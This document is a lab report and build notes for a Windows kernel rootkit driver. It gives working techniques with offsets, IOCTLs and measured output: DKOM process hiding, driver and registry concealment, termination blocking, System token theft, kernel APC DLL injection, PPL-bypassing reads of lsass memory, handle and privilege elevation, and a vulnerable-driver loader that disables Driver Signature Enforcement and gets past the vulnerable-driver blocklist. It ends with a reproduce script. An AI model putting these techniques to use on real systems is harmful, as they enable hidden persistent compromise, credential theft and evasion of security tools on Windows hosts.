# Ring 0 test in UMBRA-LAB (VirtualBox)

Driver: `km/wincache_km.c` -> `wincache_km.sys` (WDM, C, WDK 10.0.26100.0, MSVC 14.52).
Guest: Windows 11 build 10.0.26300.0, `testsigning=Yes`, SecureBoot off, no HVCI,
test cert `CN=WraithCache Dev Test` imported into `LocalMachine\Root` +
`TrustedPublisher`. Driver signed with `signtool /fd sha256`.

Service: `wincache_km` (`type= filesys`, `start= demand`), minifilter altitude
`370080`, instance name **`WRCK Instance`** (must not match the `wincache_*`
registry filter, see notes).

## Result (State = 1, all toggles on, StripMask = 1)

| Check (kmprobe) | Value | Meaning |
|---|---|---|
| `PROC_DUMMY_VISIBLE` | 0 | DKOM hide via `ActiveProcessLinks` (offset `0x1D8`) |
| `NT_PROC_DUMMY_VISIBLE` | 0 | `NtQuerySystemInformation` no longer lists it |
| `DRV_MODULE_VISIBLE` | 0 | driver unlinked from `PsLoadedModuleList` |
| `REG_SVC_KEY_VISIBLE` / `REG_SVC_ENUM` | 0 / `found=0` | service key hidden from enumeration |
| `REGVAL_LIST` | `wincache_secret` absent | value hidden from enumeration |
| `REGVAL_SECRET_QUERY_RC` | 2 (`FILE_NOT_FOUND`) | direct query blocked |
| `FILE_OPEN_OK` | 0 (err 2) | minifilter denies opens under `C:\ProgramData\WinCache` |
| `FILE_DIR_IN_PROGRAMDATA` | 0 | directory hidden from listing |
| `FILE_LISTDIR_FAIL` | 3 | listing inside the hidden dir fails |
| `OPEN_TERMINATE_OK` | 1 | handle opens, but access mask was stripped |
| `TERMINATE_CALL_OK` | 0 (err 5) | `TerminateProcess` denied by `ObRegisterCallbacks` |
| `FILE_DIR_ENTRY_VISIBLE` | 1 | querying the hidden dir itself still works (by design) |

## A/B/A' (runtime `State` flip, no reboot, no driver reload)

| Probe field | State=1 | State=0 | State=1 again |
|---|---|---|---|
| `PROC_DUMMY_VISIBLE` | 0 | 1 | 0 |
| `NT_PROC_DUMMY_VISIBLE` | 0 | 1 | 0 |
| `DRV_MODULE_VISIBLE` | 0 | 0 (stays hidden) | 0 |
| `REG_SVC_KEY_VISIBLE` | 0 | 1 | 0 |
| `REGVAL_SECRET_QUERY_RC` | 2 | 234 | 2 |
| `FILE_OPEN_OK` | 0 | 1 | 0 |
| `FILE_DIR_IN_PROGRAMDATA` | 0 | 1 | 0 |
| `TERMINATE_CALL_OK` | 0 | 1 | 0 |
| `KM_STATUS.hidden` | 1 | 0 | 1 |

Driving `State` at runtime: flip the DWORD in the registry (the driver reloads
`Parameters` every 250 ms) and re-run `kmprobe`, or `Deployer.exe --config-only --state 0`.

## Parameters read by the driver (reloaded every 250 ms)

`State`, `DenyAccess`, `HideImages`, `HidePaths`, `HideRegKeys`, `HideRegValues`
(same names as the ring-3 version) plus the ring-0 toggles:

| Value | Default | Meaning |
|---|---|---|
| `DkomOn` | 1 | unlink matching processes from `ActiveProcessLinks` |
| `CidOn` | 1 | also swap the hidden process/thread slots in `PspCidTable` (see below) |
| `ObOn` | 1 | enable `ObRegisterCallbacks` pre-op on `PsProcessType` |
| `StripOn` | 1 | actually strip bits (0 = callback runs, no modification) |
| `StripMask` | 1 | access bits to strip; **1 = PROCESS_TERMINATE only** |
| `DevOn` | 0 | create the named control device `\Device\WincacheKm` + `\GLOBAL??\WincacheKm`; debug/scoreboard only, off in stealth |
| `BlockProcs` | (empty) | REG_MULTI_SZ image names denied at process creation (`CreationStatus = STATUS_ACCESS_DENIED`); leaf match (`ping.exe`) or path suffix |
| `BlockImages` | (empty) | REG_MULTI_SZ kernel image names denied at load: entry point patched to `mov eax, STATUS_ACCESS_DENIED; ret` via an MDL writable mapping; kernel images only (pid 0) |
| `ProtectImages` | (empty) | REG_MULTI_SZ image names to mark as protected process (PPL); leaf/suffix match |
| `ProtectLevel` | 0 | `_PS_PROTECTION` byte to write (0 = feature off): 0x61 = Light+WinTcb |
| `ProtectSig` | 0 | `_EPROCESS.SignatureLevel` byte written with it (0 = leave untouched); 62 for WinTcb |
| `ProtectSec` | 0 | `_EPROCESS.SectionSignatureLevel` byte (0 = leave untouched); 12 for WinTcb |
| `StealImages` | (empty) | REG_MULTI_SZ image names whose process gets the System primary token |
| `StealPid` | 0 | explicit target pid for the token swap (0 = use `StealImages`) |
| `InjectDll` | (empty) | REG_SZ: full DLL path for the APC inject (`LdrLoadDll`) |
| `InjectTid` | 0 | explicit target thread id (one-shot per tid) |
| `InjectImages` | (empty) | REG_MULTI_SZ target images; up to 4 threads of each matching process |
| `ElevatePid` | 0 | process whose handle table holds the handle to elevate |
| `ElevateHandle` | 0 | handle value in that table (one-shot per pid+handle) |
| `ElevateMask` | 0 | access bits OR'ed into GrantedAccess (0 => `0x1FFFFFFF`) |
| `PrivPid` | 0 | process whose primary token gets boosted (one-shot per pid) |
| `PrivBits` | 0 (=7) | bit0 privileges, bit1 integrity level 0x4000, bit2 token user -> S-1-5-18 |

### Blocking lists (BlockNewProc / BlockImageLoad)

- **Process creation**: denied inside the existing `PsSetCreateProcessNotifyRoutineEx`
  callback (the Ex callback may set `CreateInfo->CreationStatus`). `KmSuffixMatch`
  compares `ImageFileName` leaf (`ping.exe`) or a path suffix, case-insensitive.
  Measured: `ping -n 1 127.0.0.1` -> `Acesso negado.` (cmd's message on
  `CreateProcess` = ACCESS_DENIED), `blkP=1` in KM_STATUS; deleting `BlockProcs`
  lets ping work again after one 250 ms tick.
- **Image load**: `PsSetLoadImageNotifyRoutine` (registered in DriverEntry, removed on
  unload), only `pid == 0` (kernel images - user exe/dll loads are never touched).
  On a `BlockImages` match the entry point is overwritten with
  `B8 22 00 00 C0 C3` (`mov eax, STATUS_ACCESS_DENIED; ret`) by locking the page
  in an MDL and mapping it writable (`MmProbeAndLockPages(IoModifyAccess)` +
  `MmMapLockedPagesSpecifyCache(... MdlMappingNoExecute)`).
  Measured with `BlockImages=wcboot.sys`: `DseLoader --svc wcboot` -> `sc start wcboot`
  Win32 error **5 (ACCESS_DENIED)** instead of the usual 31, `sc query wcboot`
  STOPPED, `blkI=1`. (The unblocked A/B cannot be run while the service instance is
  loaded: wcboot would load a second instance of our driver and the loader
  bugchecks 0x1A/0x1016 - the process-side A/B already proves list refresh.)
- Both lists only apply while `State=1` and are reloaded every 250 ms;
  counters `blkP`/`blkI` are monotonic in `KM_STATUS`.

### Process protection (PPL)

- EPROCESS offsets, 26100/26200/26300: `SignatureLevel` 0x5F8, `SectionSignatureLevel`
  0x5F9, `Protection` 0x5FA (19041..19045 fall back to 0x878/0x879/0x87A). Set once in
  `KmInitProtOffsets` from `RtlGetVersion`; unsupported build => feature inert.
- Triple layout matches the real thing (measured on the guest with `kmprobe --ppl <pid>`
  -> new IOCTL `IOCTL_KM_PPL` 0x806 read-back):
  csrss/services/smss `0x61 / 62 / 12` (Light+WinTcb), lsass `0x41 / 60 / 8` (Lsa),
  SecurityHealthService `0x51 / 60 / 12` (Windows), MsMpEng `0x31 / 55 / 7` (Antimalware),
  normal svchost `0x00 / 2 / 2`, fontdrvhost `0x00 / 8 / 8`.
- Policy: `ProtectImages` + `ProtectLevel`/`ProtectSig`/`ProtectSec`. The worker walks
  `ActiveProcessLinks` (so a **hidden** process, DKOM-unlinked, is no longer reachable
  this way - do not put the same image in `HideImages` and `ProtectImages`), records the
  old 3 bytes in `g_ppl[16]`, writes sig/sec then the protection byte last.
- Restore: on `State=0`, on unload, and the entry is dropped by pid/pointer in the exit
  notify (`KmProcNotify`). `KM_STATUS` exposes `ppl=count` and `pplOff=0x5FA`.
- Measured A/B with `ProtectImages=ppltest.exe` (a copy of PING.EXE), level 0x61/62/12
  on the guest (pids 7252):

  | State | kmprobe --ppl 7252 | kmprobe --pid 7252 (OpenProcess PROCESS_TERMINATE) |
  |---|---|---|
  | 0 | ok=1 prot=0x00 sig=2 sec=2 | OPEN_TERMINATE_OK=1, TerminateProcess ok |
  | 1 (after 1 tick) | ok=1 **prot=0x61 sig=62 sec=12**, `ppl=1` | **OPEN_TERMINATE_OK=0 err=5 (ACCESS_DENIED)**, process stays alive |
  | 0 again (1 tick) | ok=1 prot=0x00 sig=2 sec=2 (original bytes back), `ppl=0` | OPEN_TERMINATE_OK=1, TerminateProcess ok |

- Caveat observed: a Windows 11 Notepad (store-app alias) started while its image was in
  `ProtectImages` came up and died within a few seconds (`start notepad.exe` printed
  `Acesso negado.` when the previous instance was already protected). Protection works
  for a plain Win32 image (ppltest) - use it on our own loader/agent exe, not on
  packaged/UWP apps.
- `kmprobe --ppl <pid>` prints `PPL pid=.. ok=.. prot=0x.. sig=.. sec=..` (ok=0 = lookup
  failed: pid gone; it only parses the last `--ppl` on the line).

### Scoreboard: AuxKlib + handle probe (new IOCTLs 0x806/0x807)

- `IOCTL_KM_AUX` (0x807): `AuxKlibInitialize` in DriverEntry, `AuxKlibQueryModuleInformation`
  (size probe then buffer, `sizeof(AUX_MODULE_EXTENDED_INFO)`), scans `FullPathName` for
  "wincache"/"wcboot" (ASCII, case-insensitive). Link `aux_klib.lib` in `build_km.ps1`.
  Reading: `AUX count=169 found=0 status=0x0` - same list length whether State is 0 or 1
  because the driver unlinks from `PsLoadedModuleList` in DriverEntry already.
- `IOCTL_KM_PPL` (0x806): reads `SignatureLevel`/`SectionSignatureLevel`/`Protection` for a
  pid (`kmprobe --ppl <pid>`).
- `kmprobe --hprobe <pid>`: `OpenProcess` with `PROCESS_QUERY_LIMITED_INFORMATION`,
  `QUERY_INFORMATION|VM_READ`, `ALL_ACCESS`; `NtQueryInformationProcess(ProcessImageFileName)`
  on the handle; then `NtQuerySystemInformation(SystemProcessIdInformation = 88)`.
  - hidden dummy (1284): all three opens `0 err=87` (ERROR_INVALID_PARAMETER), class 88
    `st=0xC000000B`.
  - control, visible svchost (844): QUERY_LIMITED ok and path
    `\Device\HarddiskVolume4\Windows\System32\svchost.exe`, VM_READ/ALL `err=5`,
    class 88 `st=0x0` with the same path.

### Token steal

- EPROCESS `Token` (EX_FAST_REF) offsets: **0x248** for 26100+ (26100/26200/26300),
  0x4B8 for 19041..22631 (build table; set in `KmInitProtOffsets` next to the
  protection offsets; build not supported => `tokOff=0`, feature inert).
- Mechanics (`KmStealOne`): `PsReferencePrimaryToken(PsInitialSystemProcess)` (+1 on the
  System token) and the returned pointer is written straight into the target's Token
  field - that reference becomes the one the EPROCESS holds. The old field value is
  saved **raw** (EX_FAST_REF with its low bits) in `g_tok[16]` and written back on
  restore, where the new token's reference is released with `PsDereferencePrimaryToken`
  (no double deref on the old one). Entry dropped by pid/pointer in the exit notify
  (`KmProcNotify`) without a deref - the kernel releases the field's reference on
  process delete. Idle/System (0/4) are never touched.
- Policy: `StealImages` (walk `ActiveProcessLinks`, `KmImageMatches`) or `StealPid`
  (`PsLookupProcessByProcessId`). Worker tick. `KM_STATUS` gives `tok=count` and
  `tokOff=0x248`.
- Probe: `kmprobe --tok <pid>` (OpenProcess QUERY_LIMITED -> OpenProcessToken(TOKEN_QUERY)
  -> GetTokenInformation(TokenUser) -> ConvertSidToStringSidA) prints `TOK pid= sid=`.
- Measured on UMBRA-LAB:

  | step | reading |
  |---|---|
  | baseline, ppltest.exe pid 9880, State=0 | `TOK pid=9880 sid=S-1-5-21-...-1000`; `tok=0` |
  | `StealImages=ppltest.exe`, State=1, one tick | `tok=1 tokOff=0x248`; `--tok 9880` -> `TOK_TOKEN_FAIL=5` (SYSTEM-owned token no longer openable from the lab user); process alive |
  | State=0, one tick | `tok=0`; `TOK pid=9880 sid=S-1-5-21-...-1000` again (restored) |
  | end-to-end: `StealImages=syscmd.exe` (`cmd.exe` copied to C:\UmbraLab\km\syscmd.exe), `start syscmd /c "ping -n 8 ... & whoami > who.txt & ping -n 30 ..."` | `who.txt` = `nt authority\system` |
  | poll (Start-Process syscmd + 8 x kmprobe): tok=1 from the first sample (600 ms) and 8/8 |
  | State=0 while syscmd 8824 alive | `tok=0`, `TOK pid=8824 sid=S-1-5-21-...-1000`, process alive and still running |

  Note: the child `whoami` runs on the stolen token (cmd creates children with its own
  token); the ping that delays it was spawned before the tick, so it stays lab.
  Test name `syscmd.exe` (not `cmd.exe`) so the VBox `cmd.exe` runners never match.

### APC DLL inject (InjectLibrary)

- Policy: `InjectDll` (REG_SZ: full path) + `InjectTid` (explicit thread) or
  `InjectImages` (process walk, then up to 4 threads of the pid from
  `SystemProcessInformation`). One-shot per tid (InjectTid) / per pid (InjectImages) in
  `g_injDone[16]`; worker tick; restored nothing (once the DLL is loaded it stays).
- `LdrLoadDll` resolved lazily on first use (`KmNtdllExport`, log line `[WCRK-KM]
  LdrLoadDll at ...` with DbgPrint): `ZwOpenSection(\KnownDlls\ntdll.dll,
  SECTION_QUERY|SECTION_MAP_READ)` -> `ZwQuerySection(class 1)` -> `TransferAddress` is
  the user-mode ntdll base (same in every process) -> `ZwMapViewOfSection` into the
  System process (pid 4) -> parse `IMAGE_DIRECTORY_ENTRY_EXPORT` of the view ->
  `base + AddressOfFunctions[ord]`. Status shows `ldr=1` once resolved.
- Per injection (`KmInjectThread`): `ZwOpenProcess(PROCESS_ALL_ACCESS, kernel handle,
  ClientId = thread's pid)` -> `ZwAllocateVirtualMemory(sizeof(UNICODE_STRING) + len +
  2, MEM_COMMIT|MEM_RESERVE, PAGE_READWRITE)` -> pack `{UNICODE_STRING{Length,
  MaximumLength, Buffer = target + 16}, path}` in non-paged pool -> `KeStackAttachProcess`
  + `RtlCopyMemory` into the target -> `ExAllocatePool2(NON_PAGED, sizeof(KAPC))` ->
  `KeInitializeApc(apc, thread, 0 /*OriginalApcEnvironment*/, KmApcFree, NULL,
  LdrLoadDll, UserMode, NULL)` -> `KeInsertQueueApc(apc, NULL, target,
  IO_NO_INCREMENT)` -> `KeAlertThread(thread, UserMode)`.
  Argument mapping in the user APC: `NormalContext` = SearchPath (NULL),
  `SystemArgument1` = DllCharacteristics (0), `SystemArgument2` = DllName (the packed
  `UNICODE_STRING` in target memory). The 4th argument (`BaseAddress`) is whatever the
  dispatcher leaves in r9; measured harmless (process alive, DLL loaded).
  `KmApcFree` (KernelRoutine) bumps `g_injKern` and frees the KAPC. The target's
  unicode-string buffer is not freed (small leak per injection, documented).
- Status: `inj=`, `injErr=`, `ldr=`, `kern=`. `injErr`: 0x30 ntdll resolve failed,
  0x40/0x51 PsLookupThreadByThreadId failed, 0x50 no threads, 0x100|st ZwOpenProcess,
  0x200|st ZwAllocateVirtualMemory, 0x400 copy fault, 0x500 KAPC pool, 0x600
  KeInsertQueueApc false.
- `SystemProcessInformation` x64 layout used in kernel: `NextEntryOffset` 0x0,
  `NumberOfThreads` 0x4, `UniqueProcessId` 0x50, **Threads[0] 0x100** (NOT 0xF8 - the
  first version read garbage tids: injErr=0x51; verified with a user-mode dump of the
  buffer: ClientId.UniqueProcess at entry+0x128 = pid, ClientId.UniqueThread at +0x130),
  thread stride 0x50, tid at thread+0x30.
- Test DLL: `km/wctestdll.c` (`build_dll.ps1`): DllMain(PROCESS_ATTACH) writes
  `C:\UmbraLab\km\inj.txt` = `INJ pid=<pid> module=<exe> dll=<hinst>`. Sanity check:
  `rundll32 C:\UmbraLab\km\wctestdll.dll,noop` -> marker with rundll32 ✓.
- Measured on UMBRA-LAB:

  | step | reading |
  |---|---|
  | ppltest pid 4660, tids 8104,1412,2492,5896; `InjectTid` = each in turn | tids 8104/1412/2492: `inj` incremented, `kern` reached 2, no `inj.txt` (KernelRoutine ran, `LdrLoadDll` in those threads did not load); tid 5896: `HIT file=INJ pid=4660 ... module=C:\UmbraLab\km\ppltest.exe dll=00007FFD370B0000`, process alive |
  | after the thread-offset fix (`InjectImages=ppltest.exe`, `InjectDll=C:\UmbraLab\km\wctestdll.dll`) | pid 1244: `HIT file=INJ pid=1244 module=C:\UmbraLab\km\ppltest.exe dll=00007FF842000000`; `inj=1 injErr=0x0 ldr=1 kern=1`; alive |
  | 5 s later (ticks keep running) | `inj=1 kern=1` (no repeat) |

  Note: the first thread of the list is not guaranteed to complete the load (a thread
  inside the loader lock / terminating thread can deliver the APC but fail inside
  LdrLoadDll) - that is why the image path queues up to 4 threads per pid.

### Kernel memory read + handle elevation (MemRead / ElevateHandle)

- `IOCTL_KM_READ` (`0x808`, buffered): in `KM_READ_REQ {pid, size, addr}`,
  out `KM_READ_IO {st, got, base, addr, data[1024]}`. `addr == 0` means the image
  base: `PsGetProcessSectionBaseAddress(proc)` (also filled into `base`).
  `KeStackAttachProcess` + `ProbeForRead` + `RtlCopyMemory` inside `__try`;
  `__except` returns the exception code in `st`. No handle involved, so it reads
  PPL processes (lsass) that no user-mode handle can open.
  `kmprobe --read <pid> [addr] [size]` prints `READ ...`, a hex dump and
  `READ_ASC="..."`.
- Pitfall found while measuring: `PsGetProcessSectionBaseAddress` is **not
  declared** in the WDK km headers we include -> implicit `int` -> the pointer got
  truncated/sign-extended (`base=0xFFFFFFFFDF490000` for lsass, `0x60870000` for
  explorer, read `st=0xC0000005`). Fix:
  `NTSYSAPI PVOID NTAPI PsGetProcessSectionBaseAddress(PEPROCESS);` -> bases
  `0x7FF6...` and reads succeed. (MSVC only warns C4013 at /W3.)
- Handle elevation (`KmApplyElevate`, worker tick, policy `ElevatePid` +
  `ElevateHandle` + `ElevateMask`): `PsLookupProcessByProcessId` ->
  `EPROCESS.ObjectTable` at **0x300** (26100+ only; other builds leave elevating
  off) -> `_HANDLE_TABLE.TableCode` at `+0x8` -> `level = TableCode & 3` ->
  entry decode (`ExpLookupHandleTableEntry`: level 0 `entries + h<<2`; level 1
  indirect `(h>>10)<<3 - 1`; level 2 two indirections) -> `GrantedAccess` at
  `entry + 8` -> OR the mask (clamped `0x1FFFFFFF`) -> write. One-shot per
  (pid, handle) pair; counters `eleDone/eleOld/eleNew` in `KM_STATUS`. No restore:
  the elevated access lives as long as that handle.
- `kmprobe --elev <pid>`: reads the base through `IOCTL_KM_READ`, opens
  `PROCESS_QUERY_LIMITED_INFORMATION`, tries `ReadProcessMemory` (fails), writes
  `ElevatePid=<own pid>` / `ElevateHandle=<handle>`, waits 1.2 s, tries
  `ReadProcessMemory` again.
- Measured on UMBRA-LAB (State=1, DevOn=1):

  | step | reading |
  |---|---|
  | `kmprobe --read 892 0 16` (lsass, PPL 0x41/0x60/0x08) | `base=0x7FF604A80000 addr=0x7FF604A80000 st=0x0 got=16`, `READ_ASC="MZ.............."` |
  | bases for explorer / services / svchost / spoolsv | `0x7FF7448F0000` / `0x7FF657840000` / `0x7FF62E490000` / `0x7FF7A6F80000`, all `st=0x0` |
  | pid 4 | `base=0x0 got=0` (System has no image) |
  | `kmprobe --elev 892` | `handle=0xD0 PRE_RPM=0 err=5` (ACCESS_DENIED even for admin), `ele=1 eleOld=0x1000 eleNew=0x1FFFFFFF` (0x1000 = PROCESS_QUERY_LIMITED_INFORMATION, i.e. the decode returned exactly what was opened), `ELEV_POST_RPM=1 sz=2 MZ` |

  Caveat: lsass lets an admin `OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION)`
  but denies `ReadProcessMemory` (err=5) - that is the gap the handle elevation
  closes; the kernel `IOCTL_KM_READ` path does not need the handle at all.
- `GetKeyStroke` is **not** implemented: a kbdclass filter needs its own attach
  path (`IoAttachDevice` to `\Device\KeyboardClass0`), a scan-code translator
  and a logging file from a system thread - noisy and of little value next to
  the read primitive.

### Handle from kernel + full token privileges (GetProcHandle / GetFullPrivs)

- `IOCTL_KM_HANDLE` (`0x809`): in `KM_HANDLE_REQ {pid, access}` (access 0 =>
  `PROCESS_ALL_ACCESS`), out `KM_HANDLE_IO {st, access, handle}`.
  `PsLookupProcessByProcessId` + `ObOpenObjectByPointer(proc, 0, NULL, acc,
  *PsProcessType, KernelMode, &h)` (no `OBJ_KERNEL_HANDLE`) -> the handle lands
  in the caller's own handle table and is usable from user mode. `ObOpenObjectByPointer`
  with `AccessMode=KernelMode` does no probe and no access check (see the
  transport note below for why not `ZwOpenProcess`). `kmprobe --hget <pid> [access]` prints `HGET` (st/access/handle),
  `HGET_NAME` (`QueryFullProcessImageNameA`) and `HGET_RPM` (`ReadProcessMemory`
  at the image base obtained through `IOCTL_KM_READ`).
  Measured: **lsass (PPL 0x41/0x60/0x08)** -> `st=0x0 access=0x1FFFFF handle=0xD0`,
  `name=C:\Windows\System32\lsass.exe`, `HGET_RPM=1 err=0 MZ`; explorer -> same
  with `handle=0xD4`. The PPL restriction does not apply to a kernel-mode
  `ObOpenObjectByPointer`, so this is a third route to
  lsass memory (after `IOCTL_KM_READ` and `ElevateHandle`) and the only one that
  hands user mode a full-access handle.
- `GetFullPrivs` (`KmApplyFullPrivs`, policy `PrivPid` + `PrivBits`, worker tick,
  one-shot per pid): `PsReferencePrimaryToken` -> `_TOKEN` offsets
  (Win10 1509..Win11: `_SEP_TOKEN_PRIVILEGES` 0x40, `UserAndGroupCount` 0x7C,
  `UserAndGroups` 0x98, `IntegrityLevelIndex` 0xD0):
  - bit0: `Present = Enabled = EnabledByDefault = 0x1FFFFFFFFC`;
  - bit1: integrity SID `SubAuthority[0] = 0x4000` (System IL);
  - bit2: token-user SID (the `UserAndGroups` entry with `Attributes == 0`)
    rewritten in place to `S-1-5-18` (authority 5, count 1, SA[0] = 18).
  Each step is sanity-checked (`Revision == 1`, index/count bounds,
  `MmIsAddressValid`); failures in `privErr` (0x301/0x300/0x400). VK also sets
  `TokenFlags = IsFiltered|NotLow`; we deliberately leave `TokenFlags` alone
  (setting `IsFiltered` on a normal token is dubious). `privDone`/`privErr` in
  `KM_STATUS`. `kmprobe --priv <pid> [bits]` writes the policy, waits 1.2 s,
  prints `TOK` (SID via `OpenProcessToken`) and `PRIV_COUNT total=/enabled=`.
- Measured on UMBRA-LAB (`syscmd.exe /c "ping -n 8 ... & whoami >
  pv.txt & whoami /priv > priv.txt"`):

  | step | reading |
  |---|---|
  | `kmprobe --priv 5468 7` (syscmd pid) | `TOK pid=5468 sid=S-1-5-18`; `PRIV_COUNT total=35 enabled=35`; `priv=1 privErr=0x0` |
  | child `whoami` at t+8 s | `nt authority\system` |
  | child `whoami /priv` | all 35 rows `Enabled` (SeCreateTokenPrivilege, SeTcbPrivilege, SeLoadDriverPrivilege, SeTakeOwnershipPrivilege, ...) |

  Caveat: the token object is modified in place - it is the process's own token
  (CreateProcess duplicates the token, so it is not shared with the parent), but
  children created afterwards inherit the boosted token too. The change is not
  reversible (`PrivPid` has no undo).

## Notes from the bring-up (things that hang or break)

- **Offsets 24H2+**: `ActiveProcessLinks = 0x1D8`, `UniqueProcessId = 0x1D0`
  (build 26100 and 26300). Blind scanning finds decoy EPROCESS lists
  (`0x110`, `0x418`, `0x540`) that also validate as process chains; the driver
  uses a per-build table first (`>=26100 -> 0x1D8`, `0x448` for Win10 20H1+,
  `0x2F0`) and only falls back to scanning.
- **`ObRegisterCallbacks` returns `STATUS_ACCESS_DENIED`** unless the driver is
  linked with `/INTEGRITYCHECK` (and signed).
- **Stripping too much hangs `CreateProcess`**: removing
  `PROCESS_VM_WRITE | PROCESS_VM_OPERATION` (console PEB write),
  `PROCESS_CREATE_THREAD` or `THREAD_*` makes creation of a hidden console
  process block forever. `PROCESS_SUSPEND_RESUME` also hangs it.
  `StripMask = 1` (terminate only) is the combination that works.
- **DKOM unlink timing**: unlinking right after creation hangs the creator and
  self-looping the node (`e->Flink = e`) spins a concurrent list walker into a
  bugcheck (`0x139`). Hide is therefore delayed (~1 s, 4 worker ticks) and the
  stale links are left in place.
- **Minifilter instance name**: the registry filter hides `wincache_*` keys; if
  the instance subkey is named `wincache_km`, FltMgr fails to enumerate it and
  attaches **no instance** (file filtering silently off). Hence
  `Instances\WRCK Instance` + `DefaultInstance = WRCK Instance`.
- **Registry enumeration hiding**: rewriting `Index` in `RegNtPreEnumerateKey/Value`
  is ignored on this build; hiding is done in the post callbacks
  (`RegNtPostEnumerateKey/Value`), mapping visible index -> raw index using a
  cached list of hidden raw positions (refreshed every ~2 s).
- **Minifilter vs own registry callback**: `Instances\WRCK Instance` must exist before
  `FltRegisterFilter` runs, and creating it (or letting FltMgr read it) while
  `State=1` fails silently because the Cm callback is registered first and
  hides the service key subtree. Load with `State=0`, create the instance key,
  then flip `State=1`; the filter then shows up in `fltmc filters` at altitude
  `370080` and `KM_STATUS filter=1`.
- **Never two instances**: starting the service image while a wcboot-loaded
  instance is still in memory bugchecks `0x1A/0x1016` in
  `nt!MiUpdateDriverLoadInProgress` (stack: `MmLoadSystemImageEx+0x386 ->
  IopLoadDriver`). Reboot between the two load paths.
- **Control device on demand** (`DevOn`): with the value absent/0 the driver
  creates no device and no symlink (`devlist` empty, `\\.\WincacheKm` err 2);
  `DevOn=1` creates them on the next policy tick and `DevOn=0` deletes both.
  `kmprobe` IOCTL rows (`KM_STATUS`, `CID_*`) need `DevOn=1` (or the device
  handle is simply absent and the probe prints `IOCTL_OPEN_FAIL=2`).
- **C escape bug**: default path literal had single backslashes (C4129),
  yielding `C:ProgramDataWinCache`; must be `C:\\ProgramData\\WinCache`.
- **Policy reads**: the policy is double-buffered (65 KB `KM_POLICY`); a plain
  `g_pol = *tmp` swap raced with readers and produced page faults.
- **Copying the driver**: `VBoxManage guestcontrol copyto` fails silently while
  the `.sys` is loaded; `sc stop` first, then copy, then `sc start`.

## Reproduce

```powershell
# guest, elevated
powershell -File C:\UmbraLab\km\poc_setup.ps1    # service, instance, policy (State=0)
C:\UmbraLab\km\DseLoaderP.exe --svc wincache_km # DSE off -> load -> DSE restored
reg add HKLM\SYSTEM\CurrentControlSet\Services\wincache_km\Parameters /v State /t REG_DWORD /d 1 /f
C:\UmbraLab\km\kmprobe.exe --pid <hidden pid>
```

## DSE bypass (`km/dseloader/`)

`wincache_km.sys` is test-signed, so with `testsigning` off the SCM refuses it:
`sc start wincache_km` -> **error 577** (`STATUS_INVALID_IMAGE_HASH`).

`km/dseloader/` is the DSE-bypass loader, built with the local MSVC harness
(`build_dseloader.ps1`). It embeds a signed-but-vulnerable driver, flips the DSE
callback while that driver is loaded, and has a `--svc` mode that starts an
already-configured service instead of creating a random one:

```powershell
DseLoader.exe --svc wincache_km        # disable DSE -> sc start wincache_km -> restore DSE
DseLoader.exe C:\path\driver.sys       # create random kernel service, start, delete entry
DseLoader.exe C:\path\driver.sys filesys
```

Flow: write the embedded signed-but-vulnerable `ufudev64.sys`
to `%TEMP%`, register/start it as a random kernel service, open `\.\UFU`, get
arbitrary kernel VA read/write (IOCTL `0x8010204E` / `0x80102051`), resolve
`SeCiCallbacks` and `ZwFlushInstructionCache` from `ntoskrnl.pdb` (PE CodeView
GUID+Age -> msdl.microsoft.com symbol server -> DbgHelp), overwrite
`SeCiCallbacks + 0x20` with `ZwFlushInstructionCache`, start the target, write the
original callback back, stop/delete the vulnerable-driver service and delete the
temp `.sys`.

Measured on UMBRA-LAB with `testsigning=No`:

```text
[*] target service: wincache_km
[*] writing embedded driver: C:\Users\lab\AppData\Local\Temp\1CF41298B.sys
[*] installing vulnerable driver service: d1CF41298B
> sc create d1CF41298B type= kernel binPath= "\??\C:\Users\lab\AppData\Local\Temp\1CF41298B.sys"
> sc start d1CF41298B
[+] vulnerable driver started
[+] UFU device opened
[*] disabling DSE
[+] kernel base: 0xFFFFF804B6600000
[*] downloading PDB from the Microsoft symbol server
[+] SeCiCallbacks: 0xF051A0 ZwFlushInstructionCache: 0x6B7390
[+] DSE disabled
> sc start wincache_km
[+] service wincache_km started
[*] restoring DSE
[+] DSE restored
> sc stop d1CF41298B
> sc delete d1CF41298B
[+] done
```

After that (`testsigning=No`, DSE restored):

| Check | Result |
|---|---|
| `sc query wincache_km` | `RUNNING` |
| `kmprobe` (State=1, dummy spawned) | `PROC_DUMMY_VISIBLE=0`, `NT_PROC_DUMMY_VISIBLE=0`, `DRV_MODULE_VISIBLE=0`, `REG_SVC_ENUM found=0`, `FILE_OPEN_OK=0`, `TERMINATE_CALL_OK=0 (err 5)` |
| DSE really restored | a 1-byte-modified copy of the driver -> `sc start` = **577** again |

Operational notes:

- `bcdedit /set testsigning off` must be followed by a **graceful** reboot
  (`acpipowerbutton` / normal restart); a hard `VBoxManage poweroff` right after
  loses the BCD hive write and testsigning comes back as `Yes`.
- The embedded `ufudev64.sys` is a known BYOVD driver; Defender / the Microsoft
  vulnerable-driver blocklist may block it on hosts that are not lab VMs.
  Measured on 26300 with `VulnerableDriverBlocklistEnable=1`: ufudev64 is **not**
  in `driversipolicy.p7b` and loads; a second backend (`DseLoaderP.exe` +
  `PSKD64.SYS`, arbitrary kernel VA R/W via IOCTL `0x220044`) was verified with
  the blocklist on. Full pool, cert-revocation findings and the PSKD64 request
  layout: `docs/BYOVD_ALTERNATIVES.md`.
- First run needs internet access to msdl.microsoft.com (PDB is cached under
  `%TEMP%\dbg\sym`).

## PspCidTable (cross-check for the DKOM unhide)

Removing a process from `ActiveProcessLinks` is invisible to
`NtQuerySystemInformation`, but an ARK that walks the global CID handle table
still sees it. The driver locates and patches that table at runtime
(`CidOn`, default 1).

### Locating the table (no symbols at runtime)

`nt!PspCidTable` is a pointer variable in ntoskrnl data (build 10.0.26300.0:
RVA `0xFC7CE8`, from the Microsoft PDB). `KmFindCidTable` scans the nt image
for 8-byte values that look like a kernel pool pointer, treats the target as
a `_HANDLE_TABLE` and accepts it when handle **4** decodes to
`PsInitialSystemProcess`.

`_HANDLE_TABLE` layout in this build (PDB `dt _HANDLE_TABLE`):

| Off | Field |
|---|---|
| 0x00 | `NextHandleNeedingPool` |
| 0x04 | `ExtraInfoPages` |
| **0x08** | **`TableCode`** (low 2 bits = level, base = `TableCode & ~3`) |
| 0x10 | `QuotaProcess` |
| 0x28 | `UniqueProcessId` |

`TableCode` is at **+0x08**, not at +0x00 - reading offset 0 only produces
false positives (one of them BSODs in `ObGetObjectType`).

